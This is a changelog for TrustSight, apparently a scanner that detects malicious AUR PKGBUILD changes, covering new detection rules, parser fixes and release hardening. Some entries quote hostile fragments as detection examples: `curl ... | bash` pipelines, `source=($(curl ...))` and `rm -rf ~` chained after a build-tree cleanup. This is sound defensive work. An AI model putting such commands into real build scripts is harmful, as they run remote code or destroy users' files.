- A `partial_hunk` coverage gap: a diff hunk carrying fewer lines than its header declares, with no truncation bound reporting it, is a silent partial read (a hand-sliced fixture, a stored blob capped upstream). The byte and line caps already fail closed with their own gaps; this catches the cut that reported nothing, which every array reader downstream used to treat as a whole array. Read off the typed diff's hunk arithmetic (`DiffDoc.cut_hunks`), weight 0, fails closed like every gap.
- An unresolved-source coverage gap now quotes the first offending assignment in the verdict text (`first: source=($(curl ...))`), so the reviewer is pointed at the exact line rather than a category.
- `H101` (Source Pinning Lost, MEDIUM): a `source` entry moves from pinned (a `#commit=`/`#tag=` fragment, or an archive URL carrying its version) to floating (a branch ref, HEAD, a `/latest/` path) under the same local name. P008 reports a floating source wherever one stands; H101 catches the moment a verifiable package becomes upstream-controlled. Benign corpus: 1/3739 (0.03%).
- `trustsight inspect --explain` renders the typed core's own view: the RecipeDoc of the analysed PKGBUILD (resolved scalars, array sizes, functions, the unresolved list) and the DiffDoc summary of the analysed diff (files, hunks, cut hunks), so triage and rule authoring work from what the parser believed rather than a re-read of the raw text. In `--json` the lines ride an `explain` key.
- `H102` (Maintainer Change With Signing Key Change, HIGH): the maintainer changed and `validpgpkeys` moved (H078) in the same diff, the xz shape. Each member scores on its own; the conjunction stacks the way X007 stacks its members, with H078's own detection standing in for the keyring delta.
- A property timeline for the corpus. The corpus builder already hashes every tracked property per package and reports value changes to the longitudinal rules, but the row is overwritten, so the history behind a change was lost. Every observed change is now appended to `property_transitions`, and `trustsight full-aur --transitions PACKAGE` prints one key's `old -> new` timeline, oldest first, read-only and offline, with `--json` for the machine form. No scoring change: the H048-H052 family still consumes the same breaks.
- Recipe-targeted user rules: `rules.toml` accepts a `[[structural]]` array of operator rules that ask the typed recipe instead of matching a diff line. Five primitives (`entry_added`, `entry_removed`, `host_added`, `scalar_changed`, `renamed`) match a value regex against array deltas and scalar changes, changed-line anchored so a partially visible array cannot report a hidden entry; first-seen packages degrade the change primitives to presence checks. Severity is capped at HIGH, the `[rules.R###]` controls apply, the patterns pass the same static safety gate as the R-series, and `lint-rules` checks the table. It ships with zero rules; the design and the exact semantics are in [Recipe-Targeted User Rules](explanation/static-analysis-and-resolution.md).

### Fixed

- A checksum value could be reported as a novel dependency (D001/D002). A hunk ending inside a dependency array left the dependency walker's array state open, and the next hunk's `sha256sums=('...')` lines were read as its continuation: the balanced same-line array never closed the state, so the hex sums of `sha256sums_x86_64`/`sha256sums_aarch64` scored as dependencies (`alacritree-bin` 0.14.0 scored 80 on exactly this). Any array assignment now ends an array a previous hunk left open, tracked or not.
- Source URLs extracted from a nested shell default (`${A:-${B:-https://example.org}}`) kept the trailing braces, so the added URL was recorded as `https://registry.npmjs.org}}` and flowed into scoring, novelty and the source buckets with the corruption attached. The URL cleaner strips the braces nothing opened; a balanced `${var}` inside the URL template keeps its closing brace.

### Changed

- `H029` (Package-Name Typosquat) no longer fires on a bare edit distance. A candidate must clear an absolute floor of 100 dependency observations (`[naming] h029_min_candidate_observations`), and the edit is classified: a confusable edit (adjacent transposition, homoglyph/digit substitution, separator-only change) fires at that floor, a plain edit (two unrelated real words one or two edits apart) must clear 1000 observations (`[naming] h029_plain_min_observations`). The higher plain-edit floor is the safety-first choice: it keeps every known confusable squat (`openss1`, `cur1`, `sytsemd`) and any plain edit against a genuinely popular name, at the cost of some false positives. On the package-name scan it removes the `dosbox-x` and `electron36` false positives, taking the corpus rate from 0.99 % (2/202) to 0.00 % (0/202).
- `array_diff` is a multiset delta: `gained`/`lost` keep duplicate occurrences and their order, and `reordered` compares only the matched occurrences, so a duplicate addition is a gain rather than a phantom reorder. A new `array_alignment(old, new)` reports positional correspondence (`pairs`, `inserted`, `deleted`) for arrays whose index pairing matters, which the set difference could not express. No shipped finding changes: the only consumer matched membership.
- The baseline signing key is pinned by fingerprint now: a test asserts the shipped bytes, the documented sha256 and the raw hex all agree, so a 32-byte key swap cannot pass every gate but the page. The rotation drill is written down, and the baseline workflow writes the signing key with `umask 077`.
- A baseline cycle checkpoints the SQLite WAL when it finishes, best effort, so a long watch run no longer leaves the log growing until a manual vacuum. `import-baseline` refuses a signed manifest whose `distribution_pubkey` differs from the pinned key.
- Function definitions spelled with the `function` keyword (`function build {`, with or without parentheses) and names containing hyphens are recognised by the typed recipe reader and the rule scope classifier; every scoped rule was blind inside those bodies. A differential test against the tree-sitter-bash grammar (a dev-only dependency, installed by `--extra dev`) checks the scanner on a construct set and a malicious-fixture slice, and it found both gaps.
- `H103` (Metadata And Recipe Disagree, HIGH): `.SRCINFO` and the PKGBUILD disagree on the `install=` hook, a checksum array or `depends`. H092 compares the hosts the two documents name; this compares the fields that decide what the build installs, fetches and verifies. A stale `pkgver` alone stays silent, reordering is silent, and a field carrying an unresolved variable is not compared. The per-line `source = value` spelling no longer counts as a declared source inside a PKGBUILD: it is `.SRCINFO` metadata that makepkg never reads.
- `inspect` prints the comparison base when it is the parent commit, so the first-review gap is visible in the terminal and not only under `--json`.
- Rule scope is shell-file aware everywhere, not only in the rule engine: the scope classifiers blank lines from files whose extension is not a shell one (`.json`, `.gn`, `.patch`, `.fish`, and the rest) before deciding function membership, so a `build() {` in a companion file cannot place its text inside a function makepkg calls. Extensionless companions keep the old treatment because they may be scripts. Findings on the locked corpus are unchanged; scope records change only for non-shell companion content.
- Recipe reading joins backslash continuations, exactly as the rule engine does, and maps provenance back to the first physical line: `pkgver=\` and `install=\` continuations resolve instead of reading as a bare backslash, and a continued array no longer gains a phantom entry. Rule scope is shell-file aware now: the engine shares crossfire's shell-path predicate, so a `build() {` inside a `.desktop`, a patch or a BUILD.gn cannot place the rest of that file inside a function makepkg calls. The locked corpus has neither continuation nor scoped non-shell firings, so no finding changes.
- The operator surfaces are bounded now. `array_alignment` refuses an old x new pair past `recipedoc.MAX_ALIGNMENT_CELLS` (the matcher is quadratic, so a refusal is honest where a truncated alignment would misreport moves). The tokenizer's `_MAX_TABLE_BYTES` covers array entries and is checked every pass, so an oversized variable table is a refusal rather than an unbounded response. `property_transitions` keeps at most `MAX_PROPERTY_TRANSITIONS_PER_KEY` rows per key, each extracted property set is capped at `MAX_PROPERTY_ITEMS` (which also bounds the canonical string stored per row), and `--transitions` shows the newest 500 rows by default with `--limit` to change it (`0` shows all).
- A first review with no recorded baseline says so. `comparison_base` names what every report compared against (`recorded`, `parent`, `none`, or `""` for a caller-supplied diff), and a `parent_baseline` coverage gap keeps a run that only read the parent commit Inconclusive until a baseline exists. The full-AUR path now tracks degraded stages, drifted rulesets and partial hunks like the review paths, clamps diffs by line count as well as bytes, and marks the run degraded when a structural rule or IOC entry is dropped at load. The unreachable `tokenizer_unavailable` coverage gap was removed: a dead tokenizer is the documented `failed`/`error_type` refusal.
- Recipe provenance is first-class, and the recipe-state rules anchor on it. `RecipeDoc` carries spans now (a scalar's assignment line, each array entry's first line, a function's header), and when a recipe is rebuilt from a diff the span holds the real file, line and side (`DiffDoc` exposes pre/post origins for that mapping). H099, H100, H101 and the operator structural primitives use the spans instead of re-finding a needle in raw text, which corrects their locations: an `install=` declaration used to cite the first matching line anywhere in the diff and cited none at all when only a context line matched, and a source-host swap could cite the `.SRCINFO` copy instead of the PKGBUILD entry. No score or rule-firing changes on the locked corpus; 23 findings gain a location or move to the file the rule is about.

### Fixed

- URLs in comments are no longer source URLs. `extract_urls_from_diff` skipped no line, so `# Maintainer: Name <https://aur.archlinux.org/account/name>` became the package's most suspicious "source" and scored SOURCE_BUCKET and both NOVELTY rows; `# Maintainer:` URLs also reached the history and the `source_urls` table. Whole-line comments are now skipped, and the trailing `>` an angle-bracketed URL leaves behind is stripped, so the address is the URL it names. NOVELTY rows now carry the URL that made them true, like SOURCE_BUCKET already did.
- Code-emitted findings now report the file line, not the diff-stream index. Every `analysis/` rule (`find_line_in_diff`, `_epoch_findings`, the IOC `_line_of`) numbered findings by their position in the diff stream, so a hunk header or a preceding file shifted the number: `PKGBUILD line 126` pointed at a comment, and a `--full-recipe` finding could cite line 148 of a 115-line file. `_structural_findings` projects the typed parse's line map once, so every finding names the file and line the match is actually in (or no line at all, when the index maps to nothing).
- H063 no longer says "newly introduced" under `--full-recipe`. A whole-recipe analysis has no `-` side, so every field is "new" by construction; the finding now says `epoch=N present`, which is what the run knows.
- `depends+=(...)` and the other compound dependency arrays are parsed. `_ARRAY_START_RE` required a bare `=`, so `depends+=('evil-pkg')` was invisible to every D-rule and to the dependency change summary, and `source+=(...)` was invisible to the declared-source check (a build fetch of a URL declared with `+=` read as an undeclared download). Both openers now accept the compound assignment, including the arch-suffixed forms. The last evasion gap (`depends+=`) is closed on the cold side by D003 (`makedepends+=('git')`); D001/D002 read the dependency corpus, so a new `warm` fixture category and `gate_d_series_warm` gate them with a small committed corpus seeded and assert they stay silent without it. The D-series fire rates published in the reference tables are point-in-time measurements; the next warm re-measurement will move with the appended arrays.
- Rule scope and function-body detection share one lexical scanner (`line_lex`) now. Braces inside quotes, `#` comments and heredoc bodies no longer count as code, so a heredoc writing a patch, a script or JSON can neither close a function early nor open one inside its own text; the two readers previously failed differently on exactly those inputs (a quoted `}` swallowed the next function, a `# }` closed a body). A partial diff fragment resets quote state each line and ends a heredoc at a file or hunk header, so a hunk whose closer is outside the fragment cannot blank the rest of the file. Findings are unchanged on the locked corpus; 48 diffs in heredoc-heavy companion files change scope classification only, toward treating embedded data as data. H077 no longer fires on a fetch spelled inside a heredoc.
- The crossfire pipeline rules read the resolved text, so one pipeline is scored once. `A=(curl)` then `${A[0]} ... | bash` resolves to `curl ... | bash`, R001 owns it, and X002 stands down instead of scoring the same command again; a dynamic `${A[$i]}` stays unresolved and still fires. X023 stands down when resolution names the fetch, and X009 now claims a resolved uncatalogued fetch (`C=aria2c; $C ... | bash`) that X023 used to describe wrongly. The three evasion gaps filed as R133-R135 are closed by this and the existing family: array-subscript routing by R001, nameref and command-substitution spelling by X002/X023/X007. The fixtures are relabelled to the rules that actually fire (the nameref one corrected to a working bash spelling, since `declare -n R=curl` references the *variable* `curl`, which is unset), and `gate_known_gaps_unchanged` now reports a known gap that a different rule closed, so the record cannot go stale the same way again.
- The monthly Corpus Drift Detection job rebuilds the corpus from `corpus.lock` with `git diff -W`, whose bytes are not stable across git versions, so it compared a different corpus than `baseline.json` was measured on and filed an issue every month on the hash and a few rates. It now downloads the same packed release asset `calibration.yml` uses and verifies the extracted bytes, so a reported drift is a rule change rather than a runner difference. `tests/fixtures/baseline.json` is refreshed against that canonical corpus under the shipped config (D004/H064 no longer fire with the official-names answer frozen empty, and the coverage and H027 rates moved with it).

## [0.17.1] - 2026-09-30

### Added

- `full-aur --watch` can push new alert clusters to a webhook: one HTTPS POST of a JSON document (cycle counts plus the `package`/`rule_id` pairs) per cycle that produced alerts, via `--notify URL` or `[notify] webhook` in `config.toml`. ntfy accepts the same POST, so a phone notification is one flag. A dead receiver is logged and swallowed; a quiet cycle sends nothing.
- A Docker image, published to `ghcr.io/emiliano-go/trustsight` on every release: `docker run ghcr.io/emiliano-go/trustsight:latest full-aur --watch` is the always-on scanner in a box. The image is rootless and carries no pacman, which makes it the reproducible cold environment by construction.
- A [Watching the AUR Continuously](https://docs.trustsight.org/guides/watching-the-aur/) guide: the watch loop, the bootstrap cost, systemd and Docker service setups, and the alerting payload.

### Fixed

- The calibration replay isolated the config and the database but not the host's pacman: `official_package_names` reads the machine's sync database, so `is_established_package` fired D004/H064 on benign provides-transitions only where pacman exists, and the benign flag rate measured 7.9% on an Arch box against 7.8% anywhere else. `shipped_config` now freezes the official-names answer to empty (the cold machine), the published figures move to the reproducible measurement (7.8% above the 20-point threshold, the 92.2th percentile), and the corpus asset from 0.17.0 keeps the input bytes identical on top.

## [0.17.0] - 2026-09-29

### Added

- Shell completion of package names for `inspect`, `history`, `forget` and `override`.
- `inspect --full-recipe` analyses the whole recipe, not only the changes since the last review.
- `review` reuses the recorded analysis when the package's AUR HEAD, the installed and advertised versions, the dependency depth and the ruleset fingerprint are all unchanged, so a nightly `review --all --record` only re-analyses packages that moved. A reused result carries `cached` and `cached_at` in the JSON body, and its status line names the recording's date. The cache exists only where a `--record` run wrote history; `inspect` and the Python API never serve a cached analysis. (#20)
- A coverage gap whose root cause the previous recorded analysis already carried is reported as carried: the verdict sentence and the `inspect` renderers append "unchanged since the previous review", and the JSON body carries the subset as `coverage_gaps_carried`. It is still a gap and still forbids an unflagged verdict; only the label changes. (#19)

### Changed

- A source URL on the registered domain of the package's `url=` is classified `declared_upstream` (+5) instead of `unknown` (+20), unless the same diff changes `url=`.
- The published seed (`baseline-2026-09-24`) now carries the source-URL and dependency-name corpora, not maintainers alone: 185,902 source URLs, 215,504 dependency names and 36,912 hashed maintainers, so `seed fetch` warms novelty and the D-series rules on a fresh install.
- The seeded fire-rate tables in [Measured fire rates](reports/fire-rates.md) and [Fire Rates](reports/fire-rates.md) are re-measured against the published 215,504-name corpus: D001 10 hits (0.27 %), D002 0, D003 18 (0.48 %), D004 2 (0.05 %), H030 5 (0.13 %), H029 2/202 (0.99 %). The D-series numbers are not covered by the cold-database CI gate, so these are point-in-time records.

### Security

- The sandboxed tokenizer's worker pool refuses a saturated pool at a finite deadline instead of blocking forever on a wedged holder, retires a worker that died while idle instead of handing it to a request that would fail, and closes the child's pipe handles on retirement. The pool still retires workers by request count and CPU budget. Two security gates enforce the bounded wait and the release-artifact/release-tag consistency.
- The security and regex audits read repository text as UTF-8 rather than the process locale, so a non-UTF-8 locale no longer changes or fails a gate. Security-gate path allowlists use forward slashes on every platform.
- `scripts/verify_release.py` rebuilds `HEAD` with the running interpreter (`sys.executable`) so the checksum it compares is the committed tree's, not a `python` found on `PATH`.

### Performance

- The `full-aur` metadata snapshot is parsed once per process instead of once per package, saved with compact separators through an atomic rename, and refreshed with a conditional GET (`If-None-Match`/`If-Modified-Since`) so an unchanged dump is not downloaded again.
- The typosquat scan resolves the variant-suffix list once per package instead of once per candidate name, removing tens of thousands of file `stat` calls from a `review --all` run.
- The Unicode format-control (Cf) set is cached on disk, keyed by the interpreter's Unicode version, so a later process reads a small file instead of walking all 1,114,112 code points at first use.

### Documentation

- `status` explains what a missing dependency corpus costs and points to the seed-provenance page; `seed fetch` reports the maintainer, source-URL and dependency-name counts and warns when the seed carries only maintainers. The seed build steps show the `--source-urls`/`--dependencies` hand-off, and Quickstart answers whether to build the dependency corpus, and how often.
- The bug-report template's reproduction field no longer forces a shell fence around the steps, and the Python version field is optional for AUR installs, which track the system Python. (#21)

### Fixed

- H091 now reads checksum-array parity from the complete recipe: a first-seen package is checked at all, and an element inserted into an existing `source=()` beside an unchanged `*sums=()` is caught instead of being invisible to the wholly-added-array guard. The diff path only falls back to the recipe text when the source array grew, so a pre-existing mismatch the diff merely touches stays silent.
- C004 no longer fires without a checksum being removed. The checksum parser now compares the hashes an array held on each side of the diff, scopes an array to its own file, and ignores `.SRCINFO`'s scalar `*sums = <hash>` lines, so a dropped `.SRCINFO` blank line, a tab-to-space re-indentation, or a replaced hash that spans two hunks is no longer reported as a CRITICAL entry removal.
- `cmake` cache types (`-D<VAR>:PATH=`, `:FILEPATH=`) are no longer read as PATH assignments, so a routine `cmake` invocation no longer trips H025 or H085.
- `inspect --last` analyses the commit's tree, which it already had in hand, so a history result no longer reports `tree_not_analyzed` and reads as Inconclusive for a trivial bump.
- A dependency added from an official repository (for example `lib32-glibc` from `[core]`) no longer sets `deps_not_scanned`; the gap is for a name the run did not walk, which is an AUR dependency.
- `inspect`'s installed gate checks the local pacman set instead of trustsight's own database, so a package that is installed but not yet recorded is no longer reported as "not installed".
- The novelty signals consult the seed before reporting a maintainer or a source URL as "first seen". An established maintainer the seed already knows no longer charges the per-package weight on a package's first review, and a URL the seed knows no longer charges the per-package weight. `sourceforge.net` and `freedesktop.org` join the trusted forge list, so their artifacts no longer fall into the `unknown` bucket.
- The AUR `pkgdesc` is trimmed to the 80-character packaging guideline. The previous text was 131 characters and wrapped in package browsers.
- `packaging/dev`'s `check()` installs the built wheel into a `--system-site-packages` venv with `python -m installer` instead of `pip install`, so it no longer fetches dependencies from PyPI as the builder and finds the declared `python-pytest`.
- The test suite pins `LC_ALL=C`, so a non-English locale no longer fails `check()` where git localises its messages.
- `review` and `review --deps` no longer hide a package's findings behind its status line. The `No changes in the AUR since last review` and trivial-update statuses describe the *diff*, but findings such as H029 (name typosquat), H003, `SOURCE_BUCKET` and `NOVELTY` are computed from the head recipe and the database, so an unchanged commit still fires them. They are now rendered after the status on both the Rich and plain renderers, matching the dependency card and `inspect`.
- `inspect`'s text output names the file and line of a finding (`PKGBUILD line 4`) on both renderers, so locating a finding no longer takes a trip to `--json`. (#18)
- A raw-line rule finding could cite the wrong file and line: raw candidates were indexed into the joined, blank-stripped line list while the file/line map is keyed on the raw diff lines, so one blank or continued line before the match shifted the citation, and a multi-file diff could attribute the wrong file. The tokenizer's bash affix stripping also removed the wrong span (`${v#*/}` on `a/b/c` yielded `c` instead of `b/c`; `${v##foo}` stripped a non-prefix), and a legal escape in a `${var/pat/rep}` replacement crashed the tokenizer into fail-closed instead of leaving that one expansion unresolved.
- A deleted file was summarised as a modification of `/dev/null`; the real path now appears with status `removed`. A content line starting with `--` or `++` (an unquoted array element, a configure flag at column 0) was read as a diff file header, which could flush checksum-array tracking and hide a hash swap in the same array.
- H078 (the signing-key set changed) never fired for the dominant multi-line `validpgpkeys` edit shape, where the opener is a context line and the keys change one per `+`/`-` line.
- A multi-line `source=()` array yielded only its first URL, so H031 and H034 were blind to every entry past the opener line; and only the first `rm` on a line was checked against the build tree, so `rm -rf "$srcdir/x"; rm -rf ~` evaded S002 (CRITICAL).
- The companion-tree walk recursed per directory level on an attacker-controlled tree: a ~1500-deep tree aborted the analysis with `RecursionError` instead of degrading to the `tree_not_analyzed` gap. The walk is iterative now.
- `unresolved_patterns` listed every literal added line; it now lists only what the tokenizer could not fully resolve, as documented. `_zip_trailing_bytes` returns None on a truncated EOCD record instead of raising. An unparseable source URL (unbalanced IPv6 brackets) classifies as unknown instead of crashing the analysis.
- The cached database connection never rolled back, so a write that failed mid-transaction could be committed by the next unrelated `commit()`. Re-importing a seed built under a new salt silently orphaned all maintainer history (known maintainers read as first-seen again); the stored salt now wins, and the seed's maintainer rows are skipped with a warning rather than orphaned alongside it.
- `forget --prune` was broken from both sides: the CLI refused to prune exactly when a package was gone from the AUR (a shorter reply read as truncation), while the API pruned on a partial cache answer during an outage, deleting tracked packages over a network blip. Both paths now act only on an authoritative AUR answer, and the destructive CLI prune asks for confirmation unless `--yes`. A negative `Retry-After` header or a valid-JSON-but-wrong-shape RPC body now degrade to a failed lookup instead of escaping as tracebacks.
- `db backup -o` onto the live database path hung forever in `conn.backup()`; the same-file guard now covers the equal-path case. Declining the `db vacuum` confirmation exited 1, a code the exit-code contract does not define; it exits 2. `list --sort X --limit N` limited before sorting, so the alphabetical head was sorted and the highest-risk rows were dropped. `config sync-rules --full --json` ignored `--full`. `seed migrate` crashed once the auto-migration had renamed the table. The `full-aur --watch` flag-conflict error ignored `--json`. `corpus pivot --type` rejected non-lowercase spellings that `ioc list` accepts.
- One package's verdict-rendering failure aborted the whole review batch, discarding every result; it now fails that package alone. A malformed rule template in `rules.toml` raised `IndexError` through `inspect` instead of falling back to the plain finding line. A finite `--depth` above the ceiling reported a clamped walk as complete instead of truncated, so no `deps_not_scanned` gap was recorded. `COVERAGE_GAP_REASONS` answered `in` with False before the first keyed lookup. `CycleReport.to_dict()` omitted `added`. `inspect`'s status line could print "Only pkgver and sha256sums changed" directly above its own W-series finding; it now reads triviality from the same check the JSON body uses.
- The corpus pipeline's fetch-failure path yielded a 3-tuple where the consumer unpacks four, so one failed fetch aborted the whole cycle (and `--watch` retried it forever). `extract_properties` dropped the items on the opening line of a multi-line `depends=()` or `source=()` array, and a one-line function body (`build() { make; }`) never closed, so the rest of the recipe was read as build body. A removals-only cycle returned before recording the adoption feed, dropping the removal events the Class D baselines read. A valid-but-non-object metadata snapshot crashed `corpus pivot` and `baseline build` with `AttributeError`.
- H029's popularity asymmetry was vacuous for an unobserved package (threshold 0), so an unknown name one edit from an equally obscure name could fire HIGH with a false "far more popular" claim. `build_seed` folded maintainers by raw name but hashed the normalized identity, producing duplicate `name_hash` rows and fragment counts. `load_overrides` crashed on a non-UTF-8 `overrides.json`. A corrupt bundled seed crashed the first `review` or `inspect` instead of being skipped. A malformed seed JSONL row raised an uncaught `KeyError` instead of the clean exit-2 error. The anti-analysis probe scan leaked the diff `+` marker into the finding text.
- The Calibration Gates workflow rebuilt the calibration corpus from `corpus.lock` on every run, and the rebuild is not byte-stable across git versions: CI's copy differed in a handful of diffs and measured a benign flag rate of 7.8% against the published 7.9%, failing the published-figures gate on every push. The corpus now ships as a packed release asset (`baseline-benign-corpus.tar.gz`, CI-only and unsigned), and the workflow verifies the extracted bytes against the `corpus_content_sha256` recorded in `baseline.json`, so every environment replays the same corpus.

## [0.16.1] - 2026-09-23

Twenty-four commits since v0.16.0. It carries the work that had accumulated on
`master` (the sandboxed tokenizer, runs read-only by default, the commit-pin
level, and a batch of rule and summary fixes) together with the packaging,
release-process and security fixes from reports #8 and #9 and a private source
review. No rule changes meaning, no stored state or baseline needs migration,
and a database written by 0.16.0 is read unchanged.

### Changed

- **The PKGBUILD checksum describes a version, not the branch tip.** Between
  releases, `master`'s PKGBUILD must carry the published asset's checksum.
  The checksum test and `pkgbuild.yml` now rebuild from the tag named by
  `pkgver` when it exists, and from the working tree only while a version is
  being prepared. Previously every content commit forced the checksum to the
  unreleased tree, which is how three commits replaced the published v0.16.0
  checksum and made the documented install fail. Reported in #8 and #9.
- **The release asset is built from the released commit.** `publishing.yml`
  used `$GITHUB_SHA` (the commit the workflow file sits on) rather than the
  requested target, so the tag, the PKGBUILD checksum and the asset could
  describe three trees. It now builds from the checked-out target and refuses
  a pre-existing tag that does not point at it. The release workflows and the
  signature policy are now in the critical-path set. Reported in #9.
- **The Arch CI container is pinned to a digest.** `archlinux:latest` is a
  rolling tag, so a rebuilt image could change what runs the release build
  without any commit changing. The three workflows that use it now pin the
  multi-arch index digest. Dependabot cannot update a `container:` image, so
  `.github/workflows/update-arch-container.yml` opens a weekly PR when the
  digest moves (the maintainer signs it, since it edits critical paths), and
  a Dependabot config keeps the pinned action SHAs current. Reported in #9.
- **The AUR package is now maintained by the project.** Ownership of the
  `trustsight` AUR package transferred from its original submitter to the
  TrustSight author, so the README and the installation page no longer warn
  against it. Source stays the recommended install, and the AUR package is
  documented as an AUR package like any other: it gets no special trust, and
  its PKGBUILD is the one in `packaging/aur/`, to be inspected before
  installing. Reported in #9.

- **`[experimental_rules]` renamed to `[code_rules]`.** The section toggles
  code-emitted rules (D001-D004, H015-H019), which are enabled by default and
  are not experimental; the old name made reviewers read them as off by
  default. The pre-rename name is still read as a fallback, with a
  deprecation warning, so an existing `config.toml` keeps the rules it turned
  on or off. Internal `_EXPERIMENTAL_DEFAULTS` / `_experimental_enabled` were
  renamed to `_CODE_RULE_DEFAULTS` / `_code_rule_enabled`. The separate
  `[rules] experimental` flag, which gates `rules.toml` rules, is unchanged.

### Fixed

- **Installation no longer clones a moving branch.** The instructions pinned
  nothing, so `git clone .../master` met a PKGBUILD that names one released
  version. They now check out the latest release tag, and offer
  `packaging/dev/PKGBUILD` to build the checkout in place. Reported in #9.
- **`build()` no longer downloads an unpinned build backend.** `python -m
  build --wheel` built in an isolated venv and fetched hatchling from PyPI
  with no version and no hash; it now uses `--no-isolation`, so the declared
  makedepend is the one used and the build is reproducible. Reported in #9.
- **The test suite no longer writes to the builder's home.** `check()` runs
  pytest, and `config.py` derives its paths from `$HOME` at import, so a
  `makepkg` run created and edited the builder's live configuration and
  database, and a test that shells out to git read their global git config
  (`commit.gpgsign`, `core.hooksPath`). `conftest.py` now redirects `HOME`,
  the `XDG_*_HOME` variables and `GIT_CONFIG_GLOBAL`/`GIT_CONFIG_SYSTEM`
  before the package is imported. The suite also prefers an installed package
  over the source tree, so `check()` exercises the wheel users receive rather
  than the checkout it was built from. Reported in #9.
- **The signature check runs on pushes, and reads the canonical path list.**
  It only ran on pull requests, so direct pushes to `master` bypassed it, and
  it read `CRITICAL_PATHS` from the change's own tree, so a pull request could
  remove a path from the list and then modify that path unsigned. It now also
  runs on pushes to `master` and unions the list from the base and the change.
  Reported in #9.
- **The documentation extension moved under the package.** The top-level
  `zensical_extensions` module had a generic name and the PKGBUILD's `check()`
  had to delete an inherited copy because it collided. It is now
  `trustsight.zensical_extensions`, so the docs build imports it from the
  install (`pip install -e '.[docs]'`) rather than from the working directory,
  and no generic top-level module is installed. The `docs` extra is also
  pinned to the versions in `uv.lock`, because the site is built by an
  external service that does not read the lock. Reported in #9.

- **W003 sees a patch applied through a redirection or a loop variable.**
  `_PATCH_APPLY_RE` required a literal `.patch`/`.diff` argument, so
  `patch -p1 < "$p"` and `for p in "$srcdir"/*.patch; do patch -p1 < "$p";
  done` were invisible. The runtime form is now matched; when the tree
  commits a patch it stands down, since H090 has read that patch. Reported
  by Alexander Berg (Wehrwolfmann).
- **A dropped AUR RPC connection degrades instead of escaping.** The lookup
  caught `URLError` but not the `OSError` subclasses a dropped connection
  raises (`TimeoutError`, `ConnectionResetError`, `RemoteDisconnected`) nor
  the `ValueError` an undecodable body raises, so an AUR hiccup during
  `inspect` surfaced as an unhandled failure. Reported by Alexander Berg
  (Wehrwolfmann).
- **The change summary names a source file the recipe added.** A non-URL
  `source=()` entry (a committed patch, a companion file) never reached the
  summary, which only reported added source *hosts*; the source-file entry
  is now reported alongside them. Reported by Alexander Berg
  (Wehrwolfmann).
- **The verdict no longer contradicts the version rules.** `verdict.py`
  prefixed every non-fatal result with the literal `"Version bump. "`, so a
  diff that changed the source but left `pkgver` at `1.2.3` read as a bump
  while C001/C003 fired underneath. The prefix is now derived from whether
  the diff actually moved `pkgver`, and the version-move check resolves the
  recipe's own variables: `pkgver=${_gtkver}` is judged by the value the
  diff assigns, so a real `_gtkver` bump reports C002 rather than the
  spurious C001 (HIGH) it used to.
- **A checksum change under a context declaration is detected, in both
  directions.** When a commit added or removed a hash in a multiline array
  whose `sha256sums=(` opener did not move, no detector saw it: adding one
  reported "no structural changes", and removing one was invisible to every
  checksum rule and to the change summary. The array is now tracked across
  context and added/removed lines, a removed entry fires C004 (CRITICAL),
  and a whole array deleted while the source is unchanged is reported
  through the same `checksum_behavior` value the summary and the
  verification-evidence path read - so the rule, the summary and the
  evidence cannot disagree about whether a checksum changed.
- **A `validpgpkeys` removal under a context opener disables GPG
  verification visibly.** `detect_gpg_verification_removed` looked for a
  removed line that itself carried a key; when the opener was context and
  only the keys were deleted, H024 stayed silent and the end state read as
  having no GPG verification. It now compares the reconstructed pre- and
  post-states.
- **A deleted `.sig`/`.asc` entry no longer justifies `SKIP`.** The
  signature-file check in `is_skip_justified` had no diff-side anchor, so a
  signature the diff removed - or one on a context line in another file's
  hunk - downgraded H001 from HIGH to INFO. It now reads the post-diff text.
- **H033 cannot be silenced by a no-op version line.** "Did the version
  move?" was a lexical match for `pkgver|pkgrel|epoch|…` on a changed line,
  so adding a no-op `+epoch=0` suppressed H033 on a real commit-pin move,
  and a variable-driven bump fired it falsely. The guard now compares the
  *resolved value* of `pkgver`, `pkgrel` and `epoch`, so a real rebuild
  still suppresses and a no-op line does not.
- **H087, the change summary and the FATAL verdict read the canonical
  version facts.** H087's "upstream did not move" used its own literal
  `pkgver =` scan (so a `pkgver=${_gtkver}` bump was missed); the change
  summary recomputed the move from the diff without the post-diff text (so
  the move could vanish from "What changed"); and the FATAL verdict branch
  dropped the version prefix the other two branches carry. All three now
  read `pkgver_changed` / `pkgver_old` / `pkgver_new` from the fact.
- **Host identity is one spelling everywhere.** The change summary, C006's
  domain comparison and the IOC host matcher computed the host differently
  from `buckets.canonical_host`, so `https://user@github.com:443/…` was
  `trusted_forge` to the classifier and a *new host* to the summary. All
  now route through `canonical_host`.
- **`DiffSummary` is built the same way on every producer.** The text paths
  counted `+++`/`---` header lines in `lines_added` and never populated
  `files_changed`/`file_changes`, so `is_trivial` returned true for any
  change on the bare-diff and corpus paths, and "new file"/"file removed"
  never appeared in the summary. One construction
  (`differ.diff_summary_from_text`) now serves them, matching the git
  producer's shape.
- **The corpus and git diff adapters split lines the same way.** The corpus
  path used Python's `splitlines`, which breaks on U+2028 - an ordinary
  character to makepkg - so identical recipes produced different hunks
  depending on the adapter. Both now use the shell-aware `split_lines`.
- **Maintainer identity across paths.** The git path reads
  `Name <email>` from the PKGBUILD comment while the seed and corpus store
  the bare AUR account name; hashing both whole made every git-path lookup
  miss the seed, so H026 and maintainer novelty could read one person as
  globally novel on one path and known on the other. The hashing
  chokepoint now strips the angle-bracket suffix, leaving bare names (and
  the shipped seed's existing hashes) unchanged.
- **The first run reviews instead of asking you to run again.** `review`
  downloaded the AUR metadata snapshot and returned after doing nothing;
  it now continues into discovery in the same invocation.
- **Runs are read-only by default.** Novelty observations, analysis history
  and version updates were written on every analysis, so two runs over the
  same diff could disagree and `--record` was effectively decorative.
  `review`, `inspect` and the API now persist nothing unless `--record` is
  given (`record=True` on the API), restoring the determinism promise. The
  corpus builder remains a writer by definition.

### Added

- `baseline-seed.tar.gz` now ships the source-URL and dependency-name
  corpora alongside the hashed maintainers. The v2 builder and the release
  workflow packed maintainers only, so a fresh install imported zero known
  URLs and URL novelty had nothing to compare against.

### Security

- **Dispatch inputs are passed through the environment.** `baselines.yml`
  interpolated `${{ inputs.tag }}` and `${{ inputs.ioc_source }}` directly
  into `run:` scripts in the job that writes the signing key to disk; they are
  now environment variables, so a dispatch input cannot become shell.
  Reported in #9.
- **The commit-signature check is pinned to one key.** It accepted any
  signature GitHub reported as verified, so any GPG key associated with any
  account passed. It now imports `scripts/commit_signing_key.asc` into a
